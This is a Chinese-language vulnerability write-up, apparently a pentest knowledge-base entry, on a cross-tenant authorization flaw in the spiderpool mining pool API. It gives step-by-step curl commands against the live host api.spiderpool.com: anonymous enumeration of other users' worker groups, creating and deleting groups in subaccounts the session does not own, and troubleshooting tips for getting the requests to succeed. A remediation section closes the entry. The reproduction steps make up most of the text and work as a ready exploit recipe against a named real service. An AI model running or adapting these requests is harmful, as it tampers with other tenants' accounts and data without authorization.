# spiderpool /v1/worker/* 工人组写接口跨租户 IDOR（create / delete 无归属校验）

> 条目 code: `spiderpool-worker-createWorkerGroup-deleteWorkerGroup-cross-tenant-write-idor`
> 来源：task#36 / finding_id 1708（verified / confirmed / high）
> 攻击面：`POST /v1/worker/createWorkerGroup`、`POST /v1/worker/deleteWorkerGroup`
> 配套读点：`GET /v1/sp/hashrate/user/groupHashRateWorkerCountInfos`（完全未鉴权）

## 0. 一句话

工人组写接口只校验「会话有效」，不校验请求体里的 `subaccount` 是否归当前用户所有。
任意已注册账号（哪怕 `subaccountList=[]`、从未创建过子账号）都能在他人真实子账号下
创建工人组（拿到 `groupId`），并按 `subaccount + workerGroupId + workerGroupName` 删除他人的工人组。
配合匿名可读的 groupHashRateWorkerCountInfos，构成「枚举 → 跨租户增 → 跨租户删」完整链路。

## 1. 前置条件

- 一个任意已注册账号的有效会话：
  - `Cookie: TOKEN_LOGIN=<JWT>`，或 `Authorization: Bearer <JWT>`（两者同时带亦可）
  - 实测会话 JWT `userId=150718`，`subaccountList=[]`，**不拥有** `admin` / `test1`
  - 无需管理员、无需特殊权限、无需 Verification-Token / captcha
- 目标子账号名可从未鉴权读接口直接枚举，无需事先知情。
- `X-Forwarded-For` 仅参与固定分桶，非必需，可随手给一个固定值。
- HTTPS 可达 `api.spiderpool.com`；本机有 TUN/全局代理时 `curl --noproxy '*'`，requests 设 `trust_env=False`、`verify=False`。

## 2. 参数契约（很容易踩的坑）

| 场景 | 参数名 | 大小写 |
|---|---|---|
| 读：groupHashRateWorkerCountInfos | `subAccount` | **驼峰**，写小写 `subaccount` → 400 `{"msg":"Parameter error"}` |
| 写：createWorkerGroup / deleteWorkerGroup | `subaccount` | **全小写** |
| coin | `coin` | 必须小写；`coin=BTC` → `{"msg":"Unsupported coin"}` |
| Content-Type | — | `application/x-www-form-urlencoded;charset=UTF-8`；提交 JSON 体 → 400 |

`deleteWorkerGroup` 必须同时带齐 `coin` + `subaccount` + `workerGroupId` + `workerGroupName`，缺任一 → 400。
匹配不到时返回 `{"msg":"Worker group is not exit.","code":"WORKER_GOUP_NOT_EXIST"}`（`GOUP` 原文拼写，可用于判定）。

## 3. 复现（四步，缺一不可）

### 步骤 1｜枚举目标子账号真实工人组（零凭据）

```bash
curl -sS -H 'Accept: application/json' \
  'https://api.spiderpool.com/v1/sp/hashrate/user/groupHashRateWorkerCountInfos?coin=btc&subAccount=admin'
```

```json
{"success":true,"code":"SUCCESS","data":[
  {"userName":"admin","groupId":-1,"groupInfo":{"workerGroupName":"all","coin":"btc"}},
  {"userName":"admin","groupId":0,"groupInfo":{"workerGroupName":"nogroup","coin":"btc"}},
  {"userName":"admin","groupId":758,"groupInfo":{"groupId":758,"workerGroupName":"1","coin":"btc"},
   "countInfo":{"totalWorkerCount":0}}
]}
```

`-1=all`、`0=nogroup` 是内置组，其余 `groupId`（如 758）才是用户真实工人组。
该接口完全不需要 Cookie —— 既是枚举手段，也是下面的回读验证手段。

### 步骤 2｜跨租户创建工人组（需会话）

```bash
curl -sS -X POST 'https://api.spiderpool.com/v1/worker/createWorkerGroup' \
  -H 'Cookie: TOKEN_LOGIN=<JWT userId=150718>' \
  -H 'Authorization: Bearer <同 JWT>' \
  -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' \
  --data 'coin=btc&subaccount=admin&workerGroupName=zzzz_probe_885611'
```

```http
HTTP/1.1 200
{"code":"SUCCESS"}
```

同一会话对另一个真实子账号 `test1` 同样成功：

```bash
--data 'coin=btc&subaccount=test1&workerGroupName=zzzz_probe_976057'
→ {"code":"SUCCESS"}
```

**关键**：本会话的 JWT 里没有任何 admin/test1 的归属信息，服务端没有拒绝。

### 步骤 3｜回读确认写生效（证明不是空操作）

```bash
curl -sS -H 'Accept: application/json' \
  'https://api.spiderpool.com/v1/sp/hashrate/user/groupHashRateWorkerCountInfos?coin=btc&subAccount=admin'
```

```json
{"userName":"admin","groupId":2174,
 "groupInfo":{"groupId":2174,"workerGroupName":"zzzz_probe_885611","coin":"btc"}}
```

`/subAccount=test1` 出现 `{"groupId":2175,"groupInfo":{"workerGroupName":"zzzz_probe_976057"}}`。
→ 记录确实落在他人子账号名下，而非仅返回 SUCCESS。

### 步骤 4｜跨租户删除（第二处漏洞 + 清理产物）

```bash
curl -sS -X POST 'https://api.spiderpool.com/v1/worker/deleteWorkerGroup' \
  -H 'Cookie: TOKEN_LOGIN=<同 JWT>' \
  -H 'Content-Type: application/x-www-form-urlencoded;charset=UTF-8' \
  --data 'coin=btc&subaccount=admin&workerGroupId=2174&workerGroupName=zzzz_probe_885611'
→ HTTP 200 {"code":"SUCCESS"}
```

```bash
--data 'coin=btc&subaccount=test1&workerGroupId=2175&workerGroupName=zzzz_probe_976057'
→ {"code":"SUCCESS"}
```

清理后回读：`admin` 仅剩 `all/-1`、`nogroup/0`、真实组 `758`；`test1` 仅剩 `all/-1`、`nogroup/0` —— 零残留。

## 4. 判据（必须回读，不要只看 SUCCESS）

| 检查 | 成立条件 |
|---|---|
| 归属缺失 | 会话的 JWT/session 中不含目标 subaccount，且账号从未创建过子账号（`subaccountList=[]`） |
| 写生效 | create 返回 `code=SUCCESS` **且** 匿名回读出现新 `groupId`（数值递增，实测 2174/2175） |
| 删生效 | delete 返回 `code=SUCCESS` **且** 回读中该 `groupId` 消失 |
| 非默认模板 | `groupId=-1/all`、`groupId=0/nogroup` 是内置组，不能当作命中证据 |

## 5. 失败 / 假阴性排查

1. **400 `Parameter error`**：读接口用了小写 `subaccount`（须 `subAccount`）；或删接口四字段不齐。
2. **`AUTH_ERROR` / `Login token is false`**：没带会话或 TOKEN_LOGIN 过期。这是**认证后**越权，无 Cookie 一定失败（不能当未授权漏洞报）。
3. **500 `Internal server error`**：`subaccount` 不是真实矿工子账号（填自己主账号名、随机名都会 500）。说明服务端确实按该名去查真实子账号表 —— 换一个真实子账号再试；同时可把 500 当作「该名非矿工子账号」的粗判据。
4. **`INVALID_PARAM` / `WorkerGroupName is empty`**：`workerGroupName` 为空。
5. **`Unsupported coin`**：coin 传了大写。
6. **提交 JSON 体 400**：必须 form-urlencoded。
7. **只看到 SUCCESS 就下结论**：不行，必须用未鉴权读接口回读出 `groupId`。

## 6. 危害

工人组是矿机运维的组织单元（分组统计、批量操作、告警/离线推送的载体）。跨租户增删可：
- 在他人的分组体系里插入垃圾组，破坏统计与运维视图（社工/误导）；
- 删除他人真实工人组，令其矿机分组与后续批量操作/告警失配；
- 结合匿名枚举（groupId + 组名全泄露）可定向、可重复地批量操作任意租户。

本条目与库内 `spiderpool-api-subaccount-unauth-idor-hashrate-wallet`（id 1182）的关系：
1182 覆盖 `/v1/sp/hashrate/*`、`/v1/subaccount/*`、`/v1/sp/subaccount/*` 的**只读**面，并记录
「`/v1/sp/subaccount/*` 写接口全堵（token_invalid）」；本条是 `/v1/worker/*` 写接口，
闸门只到「登录」不到「归属」，属**新的写面**，不推翻 1182 的旧结论。

## 7. 修复建议（防守方）

1. `createWorkerGroup` / `deleteWorkerGroup` 从会话取当前 userId，校验 body 中的 `subaccount` 属于该 userId 的 `subaccountList`，不匹配返回 403。
2. 不要把 `workerGroupId` 作为唯一删除键；删除前用 `(userId, subaccount, workerGroupId)` 三元组定位记录。
3. 工人组归属校验统一收敛到中间件，覆盖 `/v1/worker/*` 全部写接口，而非只按路径前缀加登录态。
4. 对 `groupHashRateWorkerCountInfos` 加鉴权或至少脱敏（该接口目前是枚举 + 回读验证的双重放大器）。
5. 写操作加审计日志与异常频率告警（同一 userId 对大量不同 subaccount 写 = 强信号）。